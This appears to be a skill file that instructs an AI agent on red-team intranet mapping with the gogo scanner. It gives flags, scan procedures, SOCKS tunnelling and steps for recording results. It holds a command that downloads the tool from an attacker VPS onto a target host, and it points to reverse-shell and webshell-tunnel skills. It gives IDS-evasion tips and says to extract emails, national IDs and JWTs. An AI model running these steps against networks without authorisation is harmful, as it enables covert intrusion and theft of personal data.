---
name: gogo-intranet
description: "gogo v2.15.0 high-performance intranet scanning engine: smart/supersmart modes, active+passive fingerprinting, key data extraction (titles/certs/JWT/email/IDs), nuclei-compatible PoCs, and low-noise rate control"
whenToUse: After entering an internal network when you need to rapidly map large subnets (/16, /12), collect fingerprints and key info, and minimize packet noise to stay undetected
role: internal
enabled: true
---

# gogo (Intranet Mapping & Fingerprinting Engine)

`gogo` = **high-concurrency, low-noise, highly configurable mapping engine** by ChainReactors, built specifically for internal red team operations: minimal-packet design, active + passive fingerprinting, key data extraction, an embedded PoC engine (`neutron`, compatible with nuclei templates), and custom DSL/workflows. **Map the surface with `gogo` first, then target specific hosts with `fscan`.**

## Division of Labor with fscan

| | gogo | fscan |
| --- | --- | --- |
| Strengths | Large-subnet mapping, fingerprinting, data extraction, packet control | Weak-credential brute-forcing, unauthorized access, high-risk vulns, exploitation |
| Default noise | Low (`--opsec`, tunable threads/timeouts) | High (600 threads + brute-force + PoCs all enabled) |
| Output | `.dat` (deflate JSON Lines) + formatter | txt/json/csv |
| Typical command | `gogo -i 10.0.0.0/8 -m ss --ping -p top2,win,db --af` | `fscan -h 10.0.0.0/24 -nobr -nopoc` |

## Binaries

```
Local     : $DSH_HOME/redteam/toolkit/gogo/gogo                (v2.15.0, 4.3MB, 3138 built-in fingerprints)
            $DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe
            $DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64
VPS       : http://<VPS_IP>:9100/gogo                          (payload directory from skill vps-reverse-shell)
Docs      : https://chainreactors.github.io/wiki/gogo/
Templates : https://github.com/chainreactors/templates

# Transfer to jump host / target and run
curl -o gogo http://<VPS_IP>:9100/gogo && chmod +x gogo
```

The install script does not download `gogo`; place the main binary at the path above manually. Windows and ARM binaries must likewise be populated manually; only the main binary above is used on the current platform.

**Zero dependencies**: single static binary with all fingerprints and extraction rules embedded — even runs on Windows 2003. **No external config files needed.**

## Discipline

1. **Scope**: exclude out-of-scope subnets via `--exclude` / `--exclude-file`. Do not scan corporate office networks or cloud metadata ranges.
2. **Check routing before scanning**: `ip a; ip route; arp -a; cat /etc/hosts` — knowing internal topology cuts scan effort in half.
3. **OPSEC**: in sensitive environments add `--opsec`, lower threads to `-t 200~500`, set timeout `-d 3`, and always pre-filter large subnets with `--ping`.
4. **Never run `-p -` (all ports) against large subnets**: that floods the network; sweep with `top2` first and run full-port scans only against confirmed live hosts.

## Core Concepts

### Port Presets (Key Feature)

```bash
gogo -P port        # List all preset tags and their corresponding ports
```

Common tags: `top1` (80,443,8080) · `top2` (hundreds of common web/service ports) · `top3` · `common` (common internal ports) · `win` (135,137,445,3389,winrm,oxid) · `db` · `http` · `docker` · `oracle` · `smb` · `all` (full range)

```bash
# Combine tags: -p top2,win,db          # Comma-separated combinations
# Port range:   -p 1-1000               # Range
# All ports:    -p -                    # Equivalent to 1-65535 (use with caution)
# Single/named: -p 6379,mysql,12345
```

### Scan Modes

| Mode | Flag | Use Case |
| --- | --- | --- |
| default | (default) | Single IP / small subnet (up to /24) |
| smart | `-m s` | /24 to /16, AB-block probing + heuristic expansion |
| supersmart | `-m ss` | Large /16+ internal networks; sample hosts first to identify active subnets |
| sc | `-m sc` | Known target subnets needing finer port coverage |

```bash
gogo -i 192.168.1.0/24 -m s  --ping -p top2,win,db --af
gogo -i 10.0.0.0/8    -m ss --ping -p top2,win,db --af
```

### Workflows (Preset Complex Commands)

```bash
gogo -P workflow     # List all workflows
gogo -w 10           # Equivalent to 10.0.0.0/8 supersmart full run (all ports)
gogo -w 172          # 172.16.0.0/12
gogo -w 192          # 192.168.0.0/16
gogo -w interc       # Common internal C-blocks (10/172/192 ranges)
gogo -w 10 -i 11.0.0.0/8 -p top2   # CLI flags override workflow defaults
```

## Flag Reference (Verified v2.15.0 `-h`)

> **Multi-character flags require double hyphens**: `--ipp`, `--sp`, `--ef`, `--af`. Single hyphens apply only to single-letter flags like `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j`.

**Input**
```
-i/--ip   192.168.1.1/24,172.16.1.1/24   Targets, comma-separated
--exclude 10.0.0.1/24        --exclude-file <file>
-l <file> Target list file    -L   Read targets from stdin
-j <file> Reuse prior results (.dat) or ip:port list to deepen scans   -J   Read from stdin
```

**Output**
```
-f <file>        Output filename          --path   Output directory
-o <fmt>         CLI output format        -O <fmt> File output format (default jsonlines)
--af             Auto-named output file (.dat, deflate JSON Lines)
--hf             Auto-named hidden file   -C  Decompress     --tee  Keep console output as well
-q/--quiet       Suppress logs, print results only (essential when piping to other tools)
-F <file>        Format/read an existing .dat file
--filter / --output-filter / --scan-filter   History filter / live filter / early stop
```

**Smart Scan**
```
-m/--mod  default|s|ss|sc    Scan mode
--ping                       ICMP pre-filter (required for large subnets)
-n/--no                      Smart discovery only; skip follow-up default scan
--sp   Smart port probe (default 80; ss mode defaults to icmp)
--ipp  AB-block IP probes (default 1,254)
```

**Performance & Stealth**
```
-t/--thread <n>     Concurrency (Linux default 4000; 200~1000 recommended on internal networks)
-d/--timeout <sec>  Timeout in seconds (default 2)
-D/--ssl-timeout    SSL timeout
--opsec             Low-noise mode (enable in sensitive environments)
-s/--spray          Port-first spraying (auto-enabled when port count >500)
--no-spray          Force-disable spraying
```

**Fingerprinting & Extraction**
```
-v/--verbose         Active fingerprinting (without it, only passive fingerprinting runs: less info, quieter)
--ff <file>          Custom fingerprint library
--extract "<regex>"  Custom extraction regex
gogo -P extract      List built-in extractors (jwt / mail / idcard / phone / ip, etc.)
```

**Vulnerabilities (neutron Engine)**
```
-e/--exploit         Enable PoC scanning (combine with -v as -ev)
-E <name>            Specify template name    --ef <file>  Specify template file
--payload <s>        Specify payload          --attack-type sniper|clusterbomb|pitchfork
```

**Proxy**
```
--proxy socks5://127.0.0.1:11111      # Verified working through suo5 / ssh -D tunnels
```

## Standard Operating Procedure (SOP)

```bash
# 0) Check local network topology
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf

# 1) Large-subnet mapping (quiet, liveness first, save to file)
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af -t 500 -d 3

# 2) Inspect results (human-readable)
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat

# 3) Full ports + active fingerprinting on live hosts
./gogo -i 10.0.1.0/24 -p - -v -t 1000 -d 3 --af

# 4) Targeted PoC check (only on hosts with matching fingerprints)
./gogo -i 10.0.1.5,10.0.1.9 -p top2 -ev -E <template_name>

# 5) Reuse prior-stage results to go deeper (avoid re-scanning)
./gogo -j ./step1.dat -p 1-65535 -v -e
```

### Mapping Through a Tunnel (Primary Internal Path)

```bash
# Prerequisite: SOCKS5 proxy established via skill suo5-tunnel or ssh -D from vps-reverse-shell
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af \
       --proxy socks5://127.0.0.1:1080 -t 300 -d 5 -q

# Verified: gogo --proxy socks5:// routes traffic through the tunnel (probing via VPS returned the VPS SSH fingerprint)
```

Over a tunnel, keep `-t` at or below 300 and raise `-d` to 5; otherwise the tunnel drops packets and causes false negatives/positives.

## Result Ingestion (Mandatory)

`gogo`'s `.dat` files are deflate-compressed JSON Lines — convert/format first, then parse and ingest:

```bash
./gogo -F ./result.dat -o json -f result.json      # Export to JSON (see verified schema below)
python3 tools/parse.py result.json
# Schema: top level is {config, ip, data:[...]}; each item has ip/port/protocol/status/frameworks/title/timing
```
```python
import json
d = json.load(open('result.json', encoding='utf-8'))
for it in d.get('data', []):
    fw = ','.join((it.get('frameworks') or {}).keys())
    print(it.get('ip'), it.get('port'), it.get('protocol'), fw, it.get('title'))
# Verified sample item: {"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
#             "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
#             "title":"SSH-2.0-OpenS","timing":26}
```

```bash
# Ingestion discipline (same as fscan)
redteam_asset_add      { engagement, ip, port, service, title, source: "gogo", tags: [...] }
redteam_web_list       # Follow-up web-fingerprint skill enriches URLs/titles
redteam_vuln_add       { engagement, target, name, severity, evidence_ref }   # Evidence required
```

**Note**: store `gogo` framework/fingerprint findings in the asset's `fingerprint` field — do not leave them only in terminal scrollback.
Sensitive data extracted during scans (emails, national IDs, JWTs) counts toward bulk sensitive data scoring — record via `redteam_vuln_add` + `redteam_score_hit` and store evidence under `runs/`.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| Flag parse error | Multi-letter flags use double hyphens (`--af`, not `-af`); `-P` only accepts `port/workflow/neutron/extract` |
| Cannot find output file | `--af` writes into the **same directory as the binary**; set `--path` to specify a directory |
| Almost no results on large subnet | `--ping` misses hosts blocking ICMP; drop `--ping` or tune probes with `--ipp` |
| Scan too slow | Increase `-t` and lower `-d`; switch `-p` to `top1`/`top2`; use `-m ss` on large subnets |
| Triggered IDS | Use `--opsec` + `-t 200` + `-d 3`; do not enable `-e`; avoid `-p -` |
| Heavy timeouts over tunnel | Lower `-t` and raise `-d`; tunnel bandwidth is the bottleneck |
| Want results without log noise | Add `-q` (required when chaining with other tools) |

## Related Skills

- `fscan-intranet`: targeted brute-forcing and exploitation after mapping
- `suo5-tunnel`: WebShell -> SOCKS5, provides the `--proxy` entry point for gogo
- `vps-reverse-shell`: tunneling and payload delivery
- `web-fingerprint` / `asset-correlation`: enriches and links gogo results into the asset graph
